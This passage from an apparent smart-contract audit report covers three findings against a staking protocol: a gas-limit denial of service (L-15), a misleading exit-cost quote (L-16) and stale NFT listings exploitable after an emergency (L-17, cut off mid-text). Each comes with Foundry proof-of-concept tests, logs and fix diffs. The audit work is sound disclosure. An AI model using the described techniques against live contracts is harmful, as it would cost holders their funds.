        MoatFactoryV4.Deployment memory d = p.factory.deployMoat(prm);
        w.m = MoatV4(d.moat);
        w.mod = NftBoostModule(d.nftBoostModule);
        w.toks = new address[](initial + added);
        for (uint256 i; i < initial; ++i) {
            address t = address(new MockERC20("Reward", "RWD", 18));
            vm.prank(admin);
            MoatV4Admin(address(w.m)).addRewardToken(t);
            w.toks[i] = t;
            MockERC20(t).mint(admin, 10_000e18);
            vm.startPrank(admin);
            MockERC20(t).approve(address(w.m), 10_000e18);
            w.m.notifyReward(t, 10_000e18, 60 days);
            vm.stopPrank();
        }
        vm.startPrank(admin);
        w.mod.setCollection(address(boostNft), 2_000);
        MoatV4Admin(address(w.m)).setNftBoostOn(true);
        vm.stopPrank();

        address[2] memory us = [alice, bob];
        for (uint256 i; i < 2; ++i) {
            token.mint(us[i], 10_000e18);
            vm.prank(us[i]);
            token.approve(address(w.m), type(uint256).max);
        }
        vm.prank(bob);
        w.m.stake(1_000e18);
        vm.prank(bob);
        w.bobId = w.m.lock(100e18, 300 days);
        vm.warp(block.timestamp + 1 days); // points exist: accumulators grow before alice's locks

        vm.startPrank(alice);
        w.m.stake(1_000e18);
        w.ids = new uint256[](LOCKS);
        for (uint256 i; i < LOCKS; ++i) {
            w.ids[i] = w.m.lock(100e18, 300 days);
            MoatV4Admin(address(w.m)).attachLock(w.ids[i]);
        }
        vm.stopPrank();
        vm.warp(block.timestamp + 1 days);
        boostNft.mint(alice, 1);
        vm.startPrank(alice);
        boostNft.approve(address(w.mod), 1);
        w.mod.stake(address(boostNft), 1);
        vm.stopPrank();
        vm.warp(block.timestamp + 1 days);

        for (uint256 i; i < added; ++i) {
            address t = address(new MockERC20("Reward", "RWD", 18));
            vm.prank(admin);
            MoatV4Admin(address(w.m)).addRewardToken(t);
            w.toks[initial + i] = t;
            if (fundAdded) {
                MockERC20(t).mint(admin, 10_000e18);
                vm.startPrank(admin);
                MockERC20(t).approve(address(w.m), 10_000e18);
                w.m.notifyReward(t, 10_000e18, 60 days);
                vm.stopPrank();
            }
        }
        vm.warp(block.timestamp + 2 days);

        // Premises.
        assertEq(w.m.attachedLocks(alice).length, LOCKS, "premise: 20 attached locks");
        assertEq(w.m.rewardTokens().length, initial + added, "premise: token count");
        (uint16 bps,) = w.m.accountBoost(alice);
        assertEq(bps, 2_000, "premise: boost NFT staked");
        assertGt(MoatV4Admin(address(w.m)).previewAccount(bob, w.toks[0]), 0, "premise: accumulators > 0");
    }

    /// One transaction from `who`, capped at `cap` gas. Returns ok, gas used and the revert data.
    function _try(address who, address target, bytes memory data, uint256 cap)
        internal
        returns (bool ok, uint256 used, bytes memory ret)
    {
        vm.prank(who);
        uint256 g0 = gasleft();
        (ok, ret) = target.call{gas: cap}(data);
        used = g0 - gasleft();
    }

    /// Gas of one call, measured with a large cap from the current state (state restored afterwards).
    function _cost(address who, address target, bytes memory data) internal returns (uint256 used) {
        uint256 snap = vm.snapshotState();
        bool ok;
        (ok, used,) = _try(who, target, data, BIG);
        assertTrue(ok, "measured call succeeds");
        vm.revertToState(snap);
    }

    /// Tries the call at a 10M cap from the current state (restored afterwards). A failure must be out of gas only:
    /// no revert data, and the same call succeeds from the same state with a large cap.
    function _fits(address who, address target, bytes memory data) internal returns (bool ok, uint256 gasNeeded) {
        uint256 snap = vm.snapshotState();
        bytes memory ret;
        (ok,, ret) = _try(who, target, data, BLOCK);
        vm.revertToState(snap);
        if (!ok) assertEq(ret.length, 0, "premise: out of gas (no revert reason)");
        gasNeeded = _cost(who, target, data);
    }

    // =====================================================================
    // 1. The team's own setup (1 + 24 tokens): the bound holds only while the added tokens are unfunded
    // =====================================================================
    function test_1_DocumentedBoundHoldsOnlyForUnfundedTokens() public {
        bytes memory unstake = abi.encodeCall(NftBoostModule.unstake, (address(boostNft), 1));
        uint256 snap = vm.snapshotState();

        World memory a = _world(1, 24, false); // the shape of test_Gas_RemainingLockLoopsUnder8M
        (bool okA, uint256 gA) = _fits(alice, address(a.mod), unstake);
        vm.revertToState(snap);

        World memory b = _world(1, 24, true); // same, but the added tokens are funded
        (bool okB, uint256 gB) = _fits(alice, address(b.mod), unstake);

        emit log_named_uint("1 + 24 tokens, added tokens unfunded: unstake gas", gA);
        emit log_named_uint("1 + 24 tokens, added tokens funded:   unstake gas", gB);
        assertTrue(okA, "unfunded: fits 10M (the documented ~5.0M)");
        assertLt(gA, 5_500_000, "unfunded: reproduces the documented figure");
        assertFalse(okB, "funded: does not fit a 10M block");
    }

    // =====================================================================
    // 2. Cost of the first boost change after K funded tokens are added (10 at deployment, 20 attached locks)
    // =====================================================================
    function test_2_CostGrowsWithEachAddedFundedToken() public {
        bytes memory unstake = abi.encodeCall(NftBoostModule.unstake, (address(boostNft), 1));
        uint256[7] memory ks = [uint256(0), 1, 3, 5, 6, 10, 15];
        uint256[7] memory g;
        bool[7] memory ok;
        for (uint256 j; j < ks.length; ++j) {
            uint256 snap = vm.snapshotState();
            World memory w = _world(10, ks[j], true);
            (ok[j], g[j]) = _fits(alice, address(w.mod), unstake);
            vm.revertToState(snap);
            emit log_named_uint(
                string.concat("added funded tokens ", vm.toString(ks[j]), ok[j] ? ", fits 10M, gas" : ", OUT OF GAS at 10M, gas"),
                g[j]
            );
        }
        assertTrue(ok[3], "5 added tokens: fits");
        assertFalse(ok[4], "6 added tokens: does not fit");
        uint256 perToken = (g[6] - g[3]) / 10;
        emit log_named_uint("gas per added funded token (20 locks)", perToken);
        // Two fresh 22.1k slots per attached lock per token, plus reads: 20 x 2 x ~22.1k = 884k, measured ~1.07M.
        assertApproxEqRel(perToken, 1_067_000, 0.05e18);
    }

    // =====================================================================
    // 3. Each party's next action alone, from the same state, at a 10M block (control: no added tokens)
    // =====================================================================
    function _everyParty(World memory w, string memory tag) internal returns (bool[8] memory ok) {
        uint256[] memory one = new uint256[](1);
        one[0] = w.ids[0];
        uint256[] memory bobOne = new uint256[](1);
        bobOne[0] = w.bobId;
        string[8] memory names = [
            "holder module.unstake (boost NFT back)",
            "holder claim(all tokens, all 20 locks)",
            "holder earlyExitLock (1 lock)",
            "holder sToken unstake",
            "bystander claim(all tokens, own lock)",
            "funder notifyReward",
            "Safe enterEmergency",
            "holder emergencyWithdraw(all 20 locks)"
        ];
        address[8] memory who = [alice, alice, alice, alice, bob, admin, safe, alice];
        address[8] memory target =
            [address(w.mod), address(w.m), address(w.m), address(w.m), address(w.m), address(w.m), address(w.m), address(w.m)];
        MockERC20(w.toks[0]).mint(admin, 1e18);
        vm.prank(admin);
        MockERC20(w.toks[0]).approve(address(w.m), 1e18);
        bytes[8] memory data = [
            abi.encodeCall(NftBoostModule.unstake, (address(boostNft), 1)),
            abi.encodeCall(MoatV4.claim, (w.toks, w.ids)),
            abi.encodeCall(MoatV4.earlyExitLock, (w.ids[0])),
            abi.encodeCall(MoatV4.unstake, (500e18)),
            abi.encodeCall(MoatV4.claim, (w.toks, bobOne)),
            abi.encodeCall(MoatV4.notifyReward, (w.toks[0], 1e18, 55 days)), // top-up at the running finish
            abi.encodeWithSelector(MoatV4Admin.enterEmergency.selector),
            abi.encodeCall(MoatV4Admin.emergencyWithdraw, (w.ids))
        ];
        for (uint256 i; i < 8; ++i) {
            uint256 snap = vm.snapshotState();
            if (i == 7) {
                vm.prank(safe);
                MoatV4Admin(address(w.m)).enterEmergency();
            }
            uint256 g;
            (ok[i], g) = _fits(who[i], target[i], data[i]);
            vm.revertToState(snap);
            emit log_named_uint(string.concat(tag, " ", names[i], ok[i] ? " OK, gas" : " OUT OF GAS at 10M, needs"), g);
        }
    }

    function test_3_EveryPartyAt10M() public {
        uint256 snap = vm.snapshotState();
        World memory c = _world(10, 0, true);
        bool[8] memory okC = _everyParty(c, "control");
        for (uint256 i; i < 8; ++i) {
            assertTrue(okC[i], "control: every action fits a 10M block");
        }
        vm.revertToState(snap);

        World memory w = _world(10, 15, true);
        bool[8] memory okW = _everyParty(w, "case   ");
        assertFalse(okW[0], "case: boost NFT unstake blocked");
        assertFalse(okW[1], "case: claim over all locks blocked");
        assertTrue(okW[2] && okW[3] && okW[4] && okW[5] && okW[6], "case: every other action fits");
        assertFalse(okW[7], "case: emergency withdrawal over all locks blocked");
    }

    // =====================================================================
    // 4. Recovery: settle the attached locks in batches first. Same rewards as one oversized call, no loss.
    // =====================================================================
    function _sum(World memory w, address u) internal view returns (uint256 s) {
        for (uint256 i; i < w.toks.length; ++i) {
            s += MockERC20(w.toks[i]).balanceOf(u);
        }
    }

    function test_4_BatchSettlementRecoversWithoutLoss() public {
        World memory w = _world(10, 15, true);
        uint256 snap = vm.snapshotState();

        // Reference: the same exit done with one oversized transaction (as on a chain with a big block).
        (bool okRef,,) = _try(alice, address(w.mod), abi.encodeCall(NftBoostModule.unstake, (address(boostNft), 1)), BIG);
        assertTrue(okRef);
        vm.warp(block.timestamp + 1 days);
        (okRef,,) = _try(alice, address(w.m), abi.encodeCall(MoatV4.claim, (w.toks, w.ids)), BIG);
        assertTrue(okRef);
        uint256 refTotal = _sum(w, alice);
        vm.revertToState(snap);

        // Recovery: settle-only claims (no tokens) over 5 locks at a time, then the unstake, all within 10M.
        uint256 worstSettle;
        for (uint256 k; k < LOCKS; k += 5) {
            uint256[] memory sub = new uint256[](5);
            for (uint256 j; j < 5; ++j) {
                sub[j] = w.ids[k + j];
            }
            (bool ok, uint256 g,) = _try(alice, address(w.m), abi.encodeCall(MoatV4.claim, (new address[](0), sub)), BLOCK);
            assertTrue(ok, "settle batch fits 10M");
            if (g > worstSettle) worstSettle = g;
        }
        (bool okU, uint256 gU,) =
            _try(alice, address(w.mod), abi.encodeCall(NftBoostModule.unstake, (address(boostNft), 1)), BLOCK);
        assertTrue(okU, "unstake fits 10M after batch settlement");
        assertEq(boostNft.ownerOf(1), alice);
        assertEq(w.m.attachedLocks(alice).length, LOCKS, "every lock stays attached");
        vm.warp(block.timestamp + 1 days);
        uint256 worstClaim;
        for (uint256 k; k < LOCKS; k += 5) {
            uint256[] memory sub = new uint256[](5);
            for (uint256 j; j < 5; ++j) {
                sub[j] = w.ids[k + j];
            }
            (bool ok, uint256 g,) = _try(alice, address(w.m), abi.encodeCall(MoatV4.claim, (w.toks, sub)), BLOCK);
            assertTrue(ok, "claim batch fits 10M");
            if (g > worstClaim) worstClaim = g;
        }
        uint256 recovered = _sum(w, alice);
        emit log_named_uint("worst settle-only batch (5 locks) gas", worstSettle);
        emit log_named_uint("boost NFT unstake after settlement gas", gU);
        emit log_named_uint("worst claim batch (5 locks, all tokens) gas", worstClaim);
        emit log_named_uint("rewards: single oversized call", refTotal);
        emit log_named_uint("rewards: batched recovery     ", recovered);
        assertGt(refTotal, 0);
        assertApproxEqAbs(recovered, refTotal, 1_000, "batched recovery pays the same (no loss)");
    }

    /// The other way out (detach every lock) works but loses boost: the attach budget then admits only 8 locks.
    function test_5_DetachRecoveryLosesBoostCapacity() public {
        World memory w = _world(10, 15, true);
        uint256 worst;
        for (uint256 i; i < LOCKS; ++i) {
            (bool ok, uint256 g,) =
                _try(alice, address(w.m), abi.encodeCall(MoatV4Admin.detachLock, (w.ids[i])), BLOCK);
            assertTrue(ok);
            if (g > worst) worst = g;
        }
        (bool okU,,) = _try(alice, address(w.mod), abi.encodeCall(NftBoostModule.unstake, (address(boostNft), 1)), BLOCK);
        assertTrue(okU);
        uint256 back;
        for (uint256 i; i < LOCKS; ++i) {
            vm.prank(alice);
            try MoatV4Admin(address(w.m)).attachLock(w.ids[i]) {
                ++back;
            } catch {}
        }
        emit log_named_uint("worst detach gas", worst);
        emit log_named_uint("locks that can be attached again (of 20)", back);
        assertEq(back, 8, "(len + 1) x 25 <= 200");
    }
}
```

Run:

```sh
forge test --match-path test/findings/L15_BoostChangeGasBoundUnfundedTokens.t.sol -vv
```

Result (5/5 pass on both the `shanghai` and `paris` builds):

```
Ran 5 tests for test/findings/L15_BoostChangeGasBoundUnfundedTokens.t.sol:L15_BoostChangeGasBoundUnfundedTokensTest
[PASS] test_1_DocumentedBoundHoldsOnlyForUnfundedTokens()
Logs:
  1 + 24 tokens, added tokens unfunded: unstake gas: 4854873
  1 + 24 tokens, added tokens funded:   unstake gas: 26351659
[PASS] test_2_CostGrowsWithEachAddedFundedToken()
Logs:
  added funded tokens 0, fits 10M, gas: 3730982
  added funded tokens 1, fits 10M, gas: 4797664
  added funded tokens 3, fits 10M, gas: 6931119
  added funded tokens 5, fits 10M, gas: 9064674
  added funded tokens 6, OUT OF GAS at 10M, gas: 10131489
  added funded tokens 10, OUT OF GAS at 10M, gas: 14398999
  added funded tokens 15, OUT OF GAS at 10M, gas: 19733967
  gas per added funded token (20 locks): 1066929
[PASS] test_3_EveryPartyAt10M()
Logs:
  control holder module.unstake (boost NFT back) OK, gas: 3730983
  control holder claim(all tokens, all 20 locks) OK, gas: 4267084
  control holder earlyExitLock (1 lock) OK, gas: 462237
  control holder sToken unstake OK, gas: 474073
  control bystander claim(all tokens, own lock) OK, gas: 1392642
  control funder notifyReward OK, gas: 224414
  control Safe enterEmergency OK, gas: 1606495
  control holder emergencyWithdraw(all 20 locks) OK, gas: 4330156
  case    holder module.unstake (boost NFT back) OUT OF GAS at 10M, needs: 19733962
  case    holder claim(all tokens, all 20 locks) OUT OF GAS at 10M, needs: 20985801
  case    holder earlyExitLock (1 lock) OK, gas: 1496741
  case    holder sToken unstake OK, gas: 1741183
  case    bystander claim(all tokens, own lock) OK, gas: 3349590
  case    funder notifyReward OK, gas: 224414
  case    Safe enterEmergency OK, gas: 3928806
  case    holder emergencyWithdraw(all 20 locks) OUT OF GAS at 10M, needs: 17895394
[PASS] test_4_BatchSettlementRecoversWithoutLoss()
Logs:
  worst settle-only batch (5 locks) gas: 6159932
  boost NFT unstake after settlement gas: 5380879
  worst claim batch (5 locks, all tokens) gas: 4163917
  rewards: single oversized call: 13699841494389859494145
  rewards: batched recovery     : 13699841494389859494145
[PASS] test_5_DetachRecoveryLosesBoostCapacity()
Logs:
  worst detach gas: 1426146
  locks that can be attached again (of 20): 8
Suite result: ok. 5 passed; 0 failed; 0 skipped
```

| Test | Setup                                                                                                         | Result                                                                                                                                                                   |
| ---- | ------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| 1    | The team's own test shape: 1 token, 20 attached locks, a boost NFT, then 24 tokens added (unfunded vs funded) | Unfunded: 4.85M, the documented "~5.0M". Funded: **26.35M**, does not fit a 10M block                                                                                    |
| 2    | 20 attached locks, 10 tokens at deployment, then K funded tokens added                                        | 3.73M + 1.07M per added token: fits at K = 5 (9.06M), out of gas from K = 6 (10.13M), 19.73M at K = 15                                                                   |
| 3    | Each party's next action alone at a 10M cap; control (no tokens added) vs case (15 added)                     | The holder's boost-NFT unstake (19.73M), `claim()` over all locks (20.99M) and `emergencyWithdraw()` over all locks (17.90M) do not fit; every other party's action does |
| 4    | Settle the locks with `claim([], ids)` in batches of 5, then unstake                                          | Every call fits (at most 6.16M); the rewards equal the single oversized call to the wei                                                                                  |
| 5    | Detach all 20 locks (the README route), then re-attach                                                        | Each detach costs up to 1.43M; only 8 of the 20 locks can be attached again                                                                                              |

## Recommendation

Check the attach budget against the maximum number of reward tokens instead of the current count, so tokens added
later can never push the loop past a block:

```diff
 // src/MoatBase.sol
-    uint256 public constant ATTACH_BUDGET = 200; // attached locks x reward tokens: bounds that loop
+    uint256 public constant ATTACH_BUDGET = 125; // attached locks x MAX_REWARD_TOKENS: 5 locks, worst case ~8.2M

 // src/MoatV4Admin.sol  attachLock
-        uint256 n = _rewardTokens.length;
-        if (len >= MAX_ATTACHED || (len + 1) * (n == 0 ? 1 : n) > ATTACH_BUDGET) revert TooManyAttached();
+        if (len >= MAX_ATTACHED || (len + 1) * MAX_REWARD_TOKENS > ATTACH_BUDGET) revert TooManyAttached();
```

An account can then attach at most 5 locks, whatever tokens are added later. The worst case (5 locks, 24 funded
tokens added after they were attached) costs 8,218,883 gas, under a 10M block. The limit drops from 20 locks, so the
five team tests that attach more than 5 need updating: `test_Attach_CapOf20()`,
`test_Attach_BudgetShrinksWithManyRewardTokens()` (`test/Boosts.t.sol`), `test_Attach_EscapeHatchWithMaxRewardTokens()`,
`test_Attach_WorstCaseRefreshGas()` and `test_Gas_RemainingLockLoopsUnder8M()` (`test/FinalReview.t.sol`). No other test
fails.

Fund the added tokens in `test_Gas_RemainingLockLoopsUnder8M()` so it measures what a live Moat pays. Funded, it
measures 26,505,341 gas on the current code, against its 8M assertion:

```diff
 // test/FinalReview.t.sol  test_Gas_RemainingLockLoopsUnder8M
         for (uint256 i; i < 24; ++i) {
-            A().addRewardToken(address(new MockERC20("R", "R", 18)));
+            MockERC20 r = new MockERC20("R", "R", 18);
+            A().addRewardToken(address(r));
+            r.mint(owner, 1_000e18);
+            r.approve(address(moat), 1_000e18);
+            moat.notifyReward(address(r), 1_000e18, 30 days);
         }
```

If the team keeps 20 attached locks instead, correct the README's recovery route:

```diff
 // README.md, Known limits
-  default target rate. A holder can always detach locks first (each detach under 1M).
+  default target rate. A holder can always settle their locks first with `claim([], ids)` in batches of 5
+  (each under 6.2M); the boost change then fits (5.4M at 20 locks x 25 tokens).
```

## Team Response

Fixed.

# [L-16] `previewEarlyExit()` Quotes the Full Early-Exit Penalty During an Emergency and a Free Exit After a Lock's End, While the Real Exits Pay 100% and Charge the 0.5% Fee

## Severity

Low Risk

**Impact: Low.** A front end that quotes it tells a holder in an emergency that leaving costs 85.6% of a lock that
`exitLock()` returns in full, and points them to `earlyExitLock()`, which reverts; a holder who trusts it values the lock
at 144.28 instead of 1,000. After a lock's end it shows a free exit that costs 0.5%. The contracts pay correctly.

**Likelihood: Medium.** `previewEarlyExit()` is the protocol's only on-chain quote of what leaving a lock costs. Every
lock is misquoted during an emergency, and every lock past its end is misquoted in normal mode.

## Description

`previewEarlyExit(id)` returns the penalty split and fee "if `id` exited early right now". No other view (the Lens
included) quotes an exit, so front ends show it as the cost of leaving a lock. It has one early return, for a lock
past its end, and no emergency case:

1. **Emergency.** `earlyExitLock()` reverts (`MoatV4.sol:284`), and `exitLock()` accepts any lock before its end and
   pays the whole amount with no fee (`MoatV4.sol:271-273`). The view still computes the linear penalty and the fee:
   855.725 of 1,000 at day 10 of a 100-day lock. The same holds for an attached lock.
2. **After the end.** The view returns `(0, 0, 0)`, while `exitLock()` charges `_fee(p.amount)`: 5 of 1,000.

The emergency case misleads holders at the moment the README tells them to withdraw: the quote says they lose most of
their lock, and the call it quotes reverts. A holder who takes the quote at its word values the lock at what is left
after the penalty and may sell it on a marketplace near that price, while `exitLock()` would return all of it. Telling
front ends to use `exitLock()` in an emergency does not help while the contract's own quote still shows the penalty.
Before the end and outside an emergency, the quote is exact (test 1).

## Location of Affected Code

`previewEarlyExit()` has no emergency case, and after the end it returns no fee:

File: [src/MoatV4.sol#L469-L478](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L469-L478)

```solidity
/// Penalty split and fee if `id` exited early right now.
function previewEarlyExit(uint256 id) public view returns (uint256 burnPart, uint256 protocolPart, uint256 fee) {
    Position storage p = positions[id];
    if (block.timestamp >= p.end) return (0, 0, 0);
    uint256 penaltyBps = (EARLY_EXIT_MAX_BPS * (p.end - block.timestamp)) / (p.end - p.start);
    uint256 penalty = (p.amount * penaltyBps) / BPS;
    burnPart = (penalty * PENALTY_BURN_BPS) / BPS;
    protocolPart = penalty - burnPart;
    fee = _fee(p.amount - penalty);
}
```

`exitLock()` accepts any lock in an emergency, with no fee, and charges the fee after the end:

File: [src/MoatV4.sol#L271-L273](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L271-L273)

```solidity
if (block.timestamp < p.end && !emergency) revert LockActive();
_updateGlobal();
uint256 fee = emergency ? 0 : _fee(p.amount);
```

`earlyExitLock()` reverts in an emergency:

File: [src/MoatV4.sol#L284](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L284)

```solidity
if (emergency) revert InEmergency();
```

## Impact

- **Wrong during an emergency, when holders need it.** 855.725 of 1,000 is quoted as lost; `exitLock()` returns 1,000.
  The quoted call, `earlyExitLock()`, reverts with `InEmergency`.
- **Holders can be led to sell far below value.** The quote leaves 144.28 of a lock that `exitLock()` pays out at 1,000,
  so a holder selling on the strength of it sells for a fraction of what they could withdraw.
- **Attached locks too.** Over 80% is quoted as lost; the account's `exitLock()` returns 1,000.
- **Wrong after every lock's end.** The quote is 0; the real exit takes 5 of 1,000.
- **Exact otherwise.** Before the end and outside an emergency the quote equals the early exit to the wei (control).
- The contracts pay correctly; the loss comes from holders acting on the quote.

## Proof of Concept

Complete PoC file: `test/findings/L16_PreviewEarlyExitMisstatesExitCost.t.sol`. It runs on the production route
(`ProtocolDeploy` and `MoatFactoryV4.deployMoat()`, the Safe as owner).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatBase} from "../../src/MoatBase.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

/// [L-16] `previewEarlyExit` is the only on-chain quote of what leaving a lock costs. In emergency it still
/// returns the full early-exit penalty, while `earlyExitLock` reverts and `exitLock` pays the whole amount with no
/// fee. After a lock's end it returns zero, while `exitLock` takes the 0.5% fee.
contract L16_PreviewEarlyExitMisstatesExitCostTest is Test {
    uint256 constant T0 = 1_000 days;
    uint256 constant LOCKED = 1_000e18;

    ProtocolDeploy.Protocol p;
    MockERC20 token;
    MoatV4 m;
    MoatV4Admin a;

    address safe = makeAddr("safe");
    address project = makeAddr("projectWallet");
    address alice = makeAddr("alice");

    function setUp() public {
        vm.warp(T0);
        p = ProtocolDeploy.deploy(safe, safe);
        token = new MockERC20("Project", "PRJ", 18);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        vm.prank(project);
        m = MoatV4(p.factory.deployMoat(prm).moat);
        a = MoatV4Admin(address(m));
        token.mint(alice, 10_000e18);
        vm.prank(alice);
        token.approve(address(m), type(uint256).max);
    }

    function _quote(uint256 id) internal view returns (uint256) {
        (uint256 burnPart, uint256 protocolPart, uint256 fee) = m.previewEarlyExit(id);
        return burnPart + protocolPart + fee;
    }

    function _received(uint256 b0) internal view returns (uint256) {
        return token.balanceOf(alice) - b0;
    }

    /// 1. Control: outside emergency and before the end, the quote is exactly what an early exit takes.
    function test_1_Control_QuoteExactBeforeTheEnd() public {
        vm.prank(alice);
        uint256 id = m.lock(LOCKED, 100 days);
        vm.warp(T0 + 30 days);
        uint256 quote = _quote(id);
        uint256 b0 = token.balanceOf(alice);
        vm.prank(alice);
        m.earlyExitLock(id);
        assertEq(_received(b0), LOCKED - quote, "exact");
    }

    /// 2. Emergency: the quote says 85.6% is lost; the early exit it quotes reverts; the real exit pays 100%.
    function test_2_EmergencyQuoteShowsPenaltyRealExitPaysAll() public {
        vm.prank(alice);
        uint256 id = m.lock(LOCKED, 100 days);
        vm.warp(T0 + 10 days);
        vm.prank(safe);
        a.enterEmergency();
        uint256 quote = _quote(id);
        emit log_named_decimal_uint("quoted cost in emergency", quote, 18);
        assertEq(quote, 855_725e15, "quote: 855.725 of 1,000 lost");
        vm.prank(alice);
        vm.expectRevert(MoatBase.InEmergency.selector);
        m.earlyExitLock(id);
        uint256 b0 = token.balanceOf(alice);
        vm.prank(alice);
        m.exitLock(id);
        assertEq(_received(b0), LOCKED, "real: everything, no fee");
    }

    /// 3. Emergency, attached lock (held by the Moat): same wrong quote; the account's exitLock pays 100%.
    function test_3_EmergencyAttachedLock() public {
        vm.startPrank(alice);
        uint256 id = m.lock(LOCKED, 200 days);
        a.attachLock(id);
        vm.stopPrank();
        vm.warp(T0 + 20 days);
        vm.prank(safe);
        a.enterEmergency();
        assertGt(_quote(id), 800e18, "quote: over 80% lost");
        uint256 b0 = token.balanceOf(alice);
        vm.prank(alice);
        m.exitLock(id);
        assertEq(_received(b0), LOCKED, "real: everything");
    }

    /// 4. After the end (normal mode): the quote is zero; the real exit takes the 0.5% fee.
    function test_4_AfterTheEndQuoteZeroButFeeTaken() public {
        vm.prank(alice);
        uint256 id = m.lock(LOCKED, 10 days);
        vm.warp(T0 + 20 days);
        assertEq(_quote(id), 0, "quote: free");
        uint256 b0 = token.balanceOf(alice);
        vm.prank(alice);
        m.exitLock(id);
        assertEq(_received(b0), 995e18, "real: 5 fee");
    }
}
```

Run:

```sh
forge test --match-path test/findings/L16_PreviewEarlyExitMisstatesExitCost.t.sol -vv
```

Result (4/4 pass on both the `shanghai` and `paris` builds):

```
[PASS] test_1_Control_QuoteExactBeforeTheEnd()
[PASS] test_2_EmergencyQuoteShowsPenaltyRealExitPaysAll()
  quoted cost in emergency: 855.725000000000000000
[PASS] test_3_EmergencyAttachedLock()
[PASS] test_4_AfterTheEndQuoteZeroButFeeTaken()
Suite result: ok. 4 passed; 0 failed; 0 skipped
```

| Test                                                 | Setup                                      | Result                                                                 |
| ---------------------------------------------------- | ------------------------------------------ | ---------------------------------------------------------------------- |
| `test_1_Control_QuoteExactBeforeTheEnd()`            | 100-day lock, early exit on day 30         | the quote equals what the exit takes                                   |
| `test_2_EmergencyQuoteShowsPenaltyRealExitPaysAll()` | 100-day lock, emergency on day 10          | quote 855.725 lost; `earlyExitLock()` reverts; `exitLock()` pays 1,000 |
| `test_3_EmergencyAttachedLock()`                     | 200-day attached lock, emergency on day 20 | quote over 800 lost; `exitLock()` pays 1,000                           |
| `test_4_AfterTheEndQuoteZeroButFeeTaken()`           | 10-day lock, exited on day 20              | quote 0; `exitLock()` pays 995                                         |

## Recommendation

Make the quote follow the exit that applies at each moment:

```diff
 // src/MoatV4.sol
-    /// Penalty split and fee if `id` exited early right now.
+    /// What leaving `id` right now costs: the penalty split and fee of an early exit before its end, the fee of
+    /// exitLock after it, nothing in emergency (exitLock pays the whole amount).
     function previewEarlyExit(uint256 id) public view returns (uint256 burnPart, uint256 protocolPart, uint256 fee) {
         Position storage p = positions[id];
-        if (block.timestamp >= p.end) return (0, 0, 0);
+        if (p.start == 0 || emergency) return (0, 0, 0);
+        if (block.timestamp >= p.end) return (0, 0, _fee(p.amount));
         uint256 penaltyBps = (EARLY_EXIT_MAX_BPS * (p.end - block.timestamp)) / (p.end - p.start);
```

The only on-chain caller, `earlyExitLock()`, reaches `previewEarlyExit()` only before the end and outside an emergency
(it reverts first otherwise), where the result is unchanged, so no exit pays a different amount; the `p.start == 0`
check keeps an unknown id at zero, as today. The core grows by 64 bytes (20,206 to 20,270). With the fix, the quote
equals what `exitLock()` pays in an emergency and after the end, cases 2 to 4 of the PoC fail as intended, and no test
in the team's suite fails.

## Team Response

Fixed.

# [L-17] `enterEmergency()` Makes Every Unexpired Lock Redeemable at Full Principal but Leaves Lockup NFT Metadata and Transfers Unchanged, so Listings Posted Before It Are Filled at the Old Price

## Severity

Low Risk

**Impact: Medium.** A holder whose lock is sold just before or after the emergency loses the gap between the price
and the principal the lock is now worth: 400 of 1,000 at a 60% price. Principal held by the Moat is not affected.

**Likelihood: Low.** It needs an emergency (Safe only, one-way) and a lock listed or sold around it. A listing posted
before the emergency needs no foreknowledge to exploit: it stays fillable, showing "Locked", until someone pushes the
lock, and a lock held by a contract (a smart wallet, an escrow listing, an NFT AMM pool) that chose no recipient is
never pushed.

## Description

A Lockup NFT trades below the principal it holds. Before its end, the holder's only way out is `earlyExitLock()`, which
loses up to 95% of the principal, so a lock's market price sits between that early-exit value and its principal. The
README presents locks as transferable positions ("Lock (get a Lockup NFT, transferable)").

`enterEmergency()` "waives every fee and penalty" (`MoatV4Admin.sol:305`). From then on `exitLock()` accepts any lock
before its end (`MoatV4.sol:271`) and pays the whole principal with no fee. Every unexpired lock jumps from its market
price to 100% of its principal in that one transaction, but nothing on the Lockup NFT side reflects it:

1. **The metadata still says "Locked".** The renderer decides "Unlocked" from the lock's end time alone, so after the
   emergency every unexpired lock still shows "Locked" and "N days left", with its old multiplier. The Lockup NFT
   emits no `MetadataUpdate` or `BatchMetadataUpdate`, so marketplaces have no signal to refresh. The protocol does
   refresh them when a lock reaches its end (`metadataUpdated()`, `MoatBase.sol:699`), but not when every lock becomes
   redeemable at once.
2. **Transfers stay open.** `MoatLockNFT._update()` only settles rewards, so listings and offers made before the
   emergency can still be filled after it.
3. **The window lasts until someone pushes the lock, and some locks are never pushed.** `emergencyReturnLocks()` burns
   the NFT and pays the holder, which ends any listing. Until a push reaches a given lock, whoever fills its listing
   pays the old price and redeems the full principal with `exitLock()`. One 10M-gas block pushes about 97 locks (case
   8), so a Moat with 1,000 locks takes about 11 blocks. The push skips every holder with code and no chosen
   recipient (`_skipPush()`), so a lock held by a smart-contract wallet, an escrow listing or an NFT AMM pool keeps its
   listing open after the push for as long as its owner does not act (cases 7 and 9).
4. **The emergency is also public before it executes.** A 2-of-3 Safe collects signatures on a proposed transaction,
   which the Safe Transaction Service lists as pending, and the execution is an ordinary mempool transaction on
   chains with a public mempool. A buyer who sees it can fill listings first.

Case 1 needs no foreknowledge at all: a seller listed a lock ten days earlier, the emergency happens, and the first
buyer to notice fills the stale listing. The seller sold a claim worth 100% at the discounted price; a holder who
never listed, or whose lock was pushed first, receives the full principal.

The protocol already treats foreknowledge of the emergency as a bug. R-09 (`MoatV4Admin.sol:306-308`): "Paying it to
current points let anyone who saw this transaction coming stake just before it and leave fee-free with most of the
remainder." After R-09 the staking route gains nothing (case 5), but the same knowledge applied to Lockup NFTs still
